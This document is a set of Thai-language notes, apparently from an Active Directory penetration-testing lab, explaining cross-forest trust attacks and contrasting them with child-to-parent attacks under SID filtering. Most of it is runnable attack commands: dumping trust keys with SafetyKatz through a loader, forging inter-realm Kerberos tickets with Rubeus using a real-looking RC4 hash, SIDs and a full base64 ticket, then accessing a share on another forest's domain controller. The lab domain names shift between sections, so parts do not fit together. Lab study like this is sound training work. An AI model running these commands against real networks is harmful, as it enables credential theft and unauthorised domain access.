# Cross Trust Attack กลุ่มที่ 2 — ข้าม Forest

---

## ก่อนอื่นต้องเข้าใจความต่างจากกลุ่มที่ 1

---

## กลุ่มที่ 1 vs กลุ่มที่ 2

```
กลุ่มที่ 1 (Child → Parent)
→ อยู่ใน Forest เดียวกัน
→ ใช้ sIDHistory ได้
→ ได้สิทธิ์ Enterprise Admin เลย!

กลุ่มที่ 2 (Cross Forest)
→ ต่าง Forest กัน
→ ใช้ sIDHistory ไม่ได้!
→ ได้แค่สิทธิ์ที่ Trust อนุญาตเท่านั้น
```

---

## ทำไม sIDHistory ใช้ไม่ได้ข้าม Forest?

เพราะ Windows มีระบบป้องกันชื่อ **SID Filtering** ครับ

```
ภายใน Forest เดียวกัน → เชื่อถือ sIDHistory
ข้าม Forest            → SID Filtering บล็อก sIDHistory ทันที!
```

เปรียบเหมือน

```
ภายในบริษัทเดียวกัน  → บัตรพนักงานเก่าใช้ได้
ข้ามไปบริษัทอื่น     → บัตรพนักงานเก่าใช้ไม่ได้เลย
                        ต้องแสดงบัตรที่บริษัทนั้นยอมรับเท่านั้น
```

---

## Forest ในแล็บนี้

```
moneycorp.local
    └── dollarcorp.moneycorp.local  ← เราอยู่ตรงนี้
    
eurocorp.local                      ← เป้าหมาย
    └── eu.eurocorp.local
            └── eu-sql
```

มี External Trust ระหว่าง dollarcorp และ eurocorp ครับ

---

## เป้าหมายของกลุ่มที่ 2

```
ไม่ใช่การได้ DA ของ eurocorp ครับ!

แต่คือ → เข้าถึง SharedwithDCorp Share 
          บน DC ของ eurocorp.local
```

---

## ขั้นตอนการโจมตี

**ขั้นที่ 1 — ดึง Trust Key ของ External Trust**

```powershell
.\Loader.exe -path .\SafetyKatz.exe -args "lsadump::evasive-trust /patch"
```

```powershell
C:\Users\Public\Loader.exe -path http://127.0.0.1:8080/SafetyKatz.exe -args "lsadump::evasive-trust /patch" "exit"
```

หรือ

```powershell
SafetyKatz.exe -Command '"lsadump::lsa /patch"'
```

→ ได้ **NTLM Hash ของ External Trust Key** มาครับ

---

**ขั้นที่ 2 — Forge Inter-realm TGT**

```powershell
.\Loader.exe -path .\Rubeus.exe -args "evasive-silver /service:krbtgt/finance.corp /rc4:837402eafa59aa1cc1155ed08f112df3 /sid:S-1-5-21-3132463012-610816204-3671931044 /user:FINANCE$ /nowrap"
```


```powershell
.\Loader.exe -path .\Rubeus.exe -args evasive-silver /service:krbtgt/tech.corp /rc4:837402eafa59aa1cc1155ed08f112df3 /sid:S-1-5-21-1600556212-896947471-994435180 /sids:S-1-5-21-3132463012-610816204-3671931044-519 /ldap /user:techadmin /nowrap
```



```powershell
.\Rubeus.exe evasive-silver /service:krbtgt/finance.corp /rc4:837402eafa59aa1cc1155ed08f112df3 /sid:S-1-5-21-3132463012-610816204-3671931044 /user:FINANCE$ /domain:finance.corp /id:500 /groups:512,519,544,513 /nowrap /domain:finance.corp
```

ค่าสำคัญครับ

```
/rc4  → NTLM Hash ของ External Trust Key
/sid  → SID ของ dollarcorp
```

→ ได้ **Forged Ticket** เป็น Base64 มาครับ

| Entry                        | ใช้เมื่อไหร่                                   |
| ---------------------------- | ---------------------------------------------- |
| **[In] dollarcorp→eurocorp** | ✅ ปลอมตั๋วไปโจมตี eurocorp (Obj.20)            |
| [Out] eurocorp→dollarcorp    | ถ้า eurocorp โจมตี dollarcorp กลับ             |
| [In-1]                       | key เก่า ไม่ใช้แล้ว                            |
| [In] dollarcorp→moneycorp    | ใช้สำหรับ Obj.18 (child→parent) คนละ objective |

---

**ขั้นที่ 3 — เอา Ticket ไปขอเข้าถึง eurocorp**


```powershell
.\Loader.exe -path .\Rubeus.exe -args asktgs /service:http/finance.corp /dc:finance-dc.finance.corp /ptt /ticket:doIFKTCCBSWgAwIBBaEDAgEWooIEMzCCBC9hggQrMIIEJ6ADAgEFoQsbCVRFQ0guQ09SUKIeMBygAwIBAqEVMBMbBmtyYnRndBsJdGVjaC5jb3Jwo4ID8TCCA+2gAwIBF6EDAgEDooID3wSCA9tUiRJx9DKjU4vur7eCZG7eojjWWQt67ZTOoZA/ud1ApUDzFs1tOei6b/gCz5mimZvYWwe+lN/QZQngPnVGQtRwxb6BSd6epuqGzWGVitcTLMU1mdZqeV1D7aybwBmK59QSvX13jwqz0thG/HXkpKIX29yCTT6vvjxxibFgn0pVoMwTjAOM6xtiMs5l6FOi7OgWfZX4xn+4L8YVNp5fVKZrUFquvAYBSVhR40WmKk9P2oxJjGi/KkQTzmqJJPHJzNoGMPM/TDW7wh1yLTIzPf28dCgCDvxbqNnuzWvdee9VnmNPxzvgeFn93VqKOfIK593yoGR3VW5ZfeMGzYlTGB5OuhTp8DcMPE8SzOD5TMWdNNJ4PdX71/OZJ/FzUgXkOEs+4sSfAL+0YzZCkxFz19g66cZgAxTWIusRThmT4w8rG3A8eKk/t8tFBtnVMEDtVom55LcTK9yarPsiuF6Vq+8n9kls6L60zk8qVxa3G68T2muZ8k0/dwctnYASoP9VPYh/888aQkgGq8oZEc8P9ltLA1kwb/0bFkHuEsNC0aLsYw3ck3rXfyuyBpAGZeGpo53XOFIrUnVbCGhDct0CcK2BZvSwcsag5Vhn04EhN1Rdh8WeM4H0bCDyI2nSlX68O1YfjY6MQJl3HeAu2hV/PL1yN0pa+5Hxf3HzUxkWopRawMeEc9TXfZsgnHreqNZWZIct1ZmkeZMcHqiJiQGAZIUSsadzrwm0SIXaSpho0ldENXDdowLDoFEXzz/HTySZbuGYzdoQ3aChVrevZT3R+3dVHJLxEFL6br3tBwa7c/qpRpd1FTTm/CPHvZxFS6p0MhuFMdT7lBi8fGO+YH8dqQqk42Zu7zNuRChBM0j/DBg4kR4yD39so2qdaFiK/vV7PNuiL7f9sM4RFJE8IpkAQ22gMd/UfHWIwPguMb1Fis9/4b2NwQqvLEfbj++Cs4W04sjia+QiVJyXtji2ALx4GtMaA4ogZULwu1pP0YT/6n1m3jBFuKbZVXMWbpnLkPpwv46vgyIKqe0pgwT3azCzWylpIZCgsSqRuER41eQEb1IdlEaBLz5qQbqVEJq8W7oTCMqtU/AiKH/k+hWaHLWAyfI1kv3Ggz8lcHbAUh1WBvtd2fsaqnrOVO8xbZGtoAvqIwr1Eu6KSNBo8aSQ1LWDPr7jWAuGTo8TALhYKOYOqoSBRhyEoP2I48F4/02ilt3ctIRaA0X3Fv5rukbXInffpxBU5qS6bfF0S/nHxxtg22uvy+MY9ilgYynC43PXYRVdOP25OfNmYNz7l6Py2ln3B7jdKOQcz4zYDm9b+22jgeEwgd6gAwIBAKKB1gSB032B0DCBzaCByjCBxzCBxKAbMBmgAwIBF6ESBBDLvKVxCZkEEgT4+5ptNcPaoQsbCVRFQ0guQ09SUKIWMBSgAwIBAaENMAsbCXRlY2hhZG1pbqMHAwUAQKAAAKQRGA8yMDI2MDkyMjEzMzQyN1qlERgPMjAyNjA5MjIxMzM0MjdaphEYDzIwMjYwOTIyMjMzNDI3WqcRGA8yMDI2MDkyOTEzMzQyN1qoCxsJVEVDSC5DT1JQqR4wHKADAgECoRUwExsGa3JidGd0Gwl0ZWNoLmNvcnA=
```

```powershell
dir \\eurocorp-dc.eurocorp.local\SharedwithDCorp\
```

---

## เปรียบเทียบกลุ่มที่ 1 และ 2

```
กลุ่มที่ 1               กลุ่มที่ 2
Trust Key ภายใน Forest   Trust Key ข้าม Forest
ใช้ sIDHistory ได้        SID Filtering บล็อก
ได้ Enterprise Admin      ได้แค่ที่ Trust อนุญาต
```

---

## สรุปง่ายๆ

```
กลุ่มที่ 1 → เหมือนย้ายแผนก แต่ยังอยู่บริษัทเดิม
             บัตรเก่าใช้ได้ → ได้สิทธิ์สูงสุด

กลุ่มที่ 2 → ข้ามไปบริษัทอื่น
             บัตรเก่าใช้ไม่ได้ → ได้แค่ห้องที่เขาอนุญาต
```

---

อยากไปดูกลุ่มที่ 3 MSSQL Database Links ต่อเลยไหมครับ?




```powershell
# forge inter-realm ticket ในชื่อ FINANCE$
.\Rubeus.exe evasive-silver /service:krbtgt/finance.corp /rc4:837402eafa59aa1cc1155ed08f112df3 /sid:S-1-5-21-3132463012-610816204-3671931044 /user:FINANCE$ /domain:finance.corp /id:500 /groups:512,519,544,513 /nowrap /domain:finance.corp
```

หรือลอง inter-realm จริงๆ โดยใช้ TGT ของ FINANCE$:

```powershell
# ขอ TGT จริงของ FINANCE$ ก่อน
.\Rubeus.exe asktgt /user:FINANCE$ /ntlm:837402eafa59aa1cc1155ed08f112df3 /domain:tech.corp /dc:tech-dc.tech.corp /nowrap

# แล้วขอ inter-realm ticket เข้า finance.corp
.\Rubeus.exe asktgs /service:krbtgt/finance.corp /dc:tech-dc.tech.corp /ticket:doI... /ptt

# แล้วขอ cifs
.\Rubeus.exe asktgs /service:cifs/finance-dc.finance.corp /dc:finance-dc.finance.corp /ptt
```

ลองเลยครับ!